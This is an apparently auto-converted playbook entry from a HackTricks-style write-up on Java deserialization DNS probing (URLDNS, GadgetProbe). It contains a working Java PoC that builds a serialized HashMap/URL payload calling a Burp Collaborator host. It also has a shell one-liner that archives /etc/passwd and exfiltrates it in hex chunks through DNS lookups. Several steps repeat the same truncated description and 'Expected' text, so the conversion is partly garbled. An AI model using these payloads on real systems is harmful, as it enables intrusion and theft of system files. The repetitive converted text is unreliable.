---
id: challenge-java-dns-deserialization-gadgetprobe-and-java-deserialization-scanner-c6a5c1
name: Java DNS Deserialization, GadgetProbe and Java Deserialization Scanner
description: The class java.net.URL implements Serializable, this means that this class can be serialized. This class have a curious behaviour. From the documentation: “Two hosts are considered equivalent if both host names can be resolved into the same IP addresses”.\ Then, every-time an URL object calls any of the functions equals or hashCode a DNS request to get the IP Address is going to be sent. Calling the function hashCode from an URL object is fairly easy, it's enough to insert this object inside a HashMap that is going to be deserialized. This is because at the end of the readObject function from 
category: web
triggers: [java dns deserialization gadgetprobe and java deserializatio, path_traversal, unknown, java, dns, deserialization, gadgetprobe, scanner]
tools: [burpsuite, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-3cf854ed1d97
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Java DNS Deserialization, GadgetProbe and Java Deserialization Scanner

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-3cf854ed1d97.json` (`TECH-B0BBC2AD53F1C3F3`)
**Source validation:** `imported`

## When to use

- Java DNS Deserialization, GadgetProbe and Java Deserialization Scanner
- path_traversal
- Unknown

## Steps

### 1. DNS request on deserialization

The class java.net.URL implements Serializable, this means that this class can be serialized. This class have a curious behaviour. From the documentation: “Two hosts are considered equivalent if both host names can be resolved into the same IP addresses”.\ Then, every-time an URL object calls any of the functions equals or hashCode a DNS request to get the IP Address is going to be sent. Calling the function hashCode from an URL object is fairly easy, it's enough to insert this object inside a H

```bash
public final class URL implements java.io.Serializable {
```

**Expected:** private void readObject(java.io.ObjectInputStream s) throws IOException, ClassNotFoundException { [ ... ] for (int i = 0; i < mappings; i++) { [ ... ] putVal(hash(key), key, value, false, false); } ... protected int hashCode(URL u) { int h = 0; // Generate the protocol part. String protocol = u.getProtocol(); if (protocol != null) h += protocol.hashCode(); // Generate the host part. InetAddress addr = getHostAddress(u); [ ... ]

### 2. DNS request on deserialization (command 2)

The class java.net.URL implements Serializable, this means that this class can be serialized. This class have a curious behaviour. From the documentation: “Two hosts are considered equivalent if both host names can be resolved into the same IP addresses”.\ Then, every-time an URL object calls any of the functions equals or hashCode a DNS request to get the IP Address is going to be sent. Calling the function hashCode from an URL object is fairly easy, it's enough to insert this object inside a H

```bash
static final int hash(Object key) {
    int h;
    return (key == null) ? 0 : (h = key.hashCode()) ^ (h >>> 16);
}
```

**Expected:** private void readObject(java.io.ObjectInputStream s) throws IOException, ClassNotFoundException { [ ... ] for (int i = 0; i < mappings; i++) { [ ... ] putVal(hash(key), key, value, false, false); } ... protected int hashCode(URL u) { int h = 0; // Generate the protocol part. String protocol = u.getProtocol(); if (protocol != null) h += protocol.hashCode(); // Generate the host part. InetAddress addr = getHostAddress(u); [ ... ]

### 3. DNS request on deserialization (command 3)

The class java.net.URL implements Serializable, this means that this class can be serialized. This class have a curious behaviour. From the documentation: “Two hosts are considered equivalent if both host names can be resolved into the same IP addresses”.\ Then, every-time an URL object calls any of the functions equals or hashCode a DNS request to get the IP Address is going to be sent. Calling the function hashCode from an URL object is fairly easy, it's enough to insert this object inside a H

```bash
public synchronized int hashCode() {
        if (hashCode != -1)
            return hashCode;

        hashCode = handler.hashCode(this);
        return hashCode;
```

**Expected:** private void readObject(java.io.ObjectInputStream s) throws IOException, ClassNotFoundException { [ ... ] for (int i = 0; i < mappings; i++) { [ ... ] putVal(hash(key), key, value, false, false); } ... protected int hashCode(URL u) { int h = 0; // Generate the protocol part. String protocol = u.getProtocol(); if (protocol != null) h += protocol.hashCode(); // Generate the host part. InetAddress addr = getHostAddress(u); [ ... ]

### 4. URLDNS payload code example

You can find the URDNS payload code from ysoserial here. However, just for make it easier to understand how to code it I created my own PoC (based on the one from ysoserial):

```bash
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.InetAddress;
import java.net.URLConnection;
import java.net.URLStreamHandler;
import java.util.HashMap;
import java.net.URL;

public class URLDNS {
	public static void GeneratePayload(Object instance, String file)
            throws Exception {
        //Serialize the constructed payload and write it to the file
        File f = new File(file);
        ObjectOutputStream out = new ObjectOutputStream(new FileOutputStream(f));
        out.writeObject(instance);
        out.flush();
        out.close();
    }
	public static void payloadTest(String file) throws Exception {
        //Read the written payload and deserialize it
        ObjectInputStream in = new ObjectInputStream(new FileInputStream(file));
        Object obj = in.readObject();
        System.out.println(obj);
        in.close();
    }
	
	public static void main(final String[] args) throws Exception {
		String url = "http://3tx71wjbze3ihjqej2tjw7284zapye.burpcollaborator.net";
		HashMap ht = new HashMap(); // HashMap that will contain the URL
		URLStreamHandler handler = new SilentURLStreamHandler();
    URL u = new URL(null, url, handler); // URL to use as the Key
    ht.put(u, url); //The value can be anything that is Serializable, URL as the key is what triggers the DNS lookup.

    // During the put above, the URL's hashCode is calculated and cached.
    // This resets that so the next time hashCode is called a DNS lookup will be triggered.
    final Field field = u.getClass().getDeclaredField("hashCode");
    field.setAccessible(true);
		field.set(u, -1);
		
		//Test the payloads
		GeneratePayload(ht, "C:\\Users\\Public\\payload.serial");
	}
}

class SilentURLStreamHandler extends URLStreamHandler {

    protected URLConnection openConnection(URL u) throws IOException {
        return null;
    }

    protected synchronized InetAddress getHostAddress(URL u) {
        return null;
    }
}
```

### 5. Java Deserialization DNS Exfil information

Make your payload execute something like the following:

```bash
(i=0;tar zcf - /etc/passwd | xxd -p -c 31 | while read line; do host $line.$i.cl1k22spvdzcxdenxt5onx5id9je73.burpcollaborator.net;i=$((i+1)); done)
```

## Placeholders to review

`URLDNS`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
